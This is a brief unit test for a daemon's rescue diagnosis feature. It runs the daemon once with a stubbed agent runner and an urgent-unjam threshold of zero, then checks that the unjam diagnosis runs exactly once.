describe("the daemon and the rescue diagnosis", () => {
  it("runs it, also with unjam.urgentAfterHours at 0", async () => {
    const f = exhausted({ unjam: { urgentAfterHours: 0 } });
    await f.pass();
    const agents = diagnosing();
    await runDaemon(f.ctx, { once: true, pollMs: 10, panel: false, unjam: false, urgentUnjam: false, rescue: true, merges: f.merges, agentRunner: () => agents.runner });
    expect(agents.count.unjam).toBe(1);
  });
});
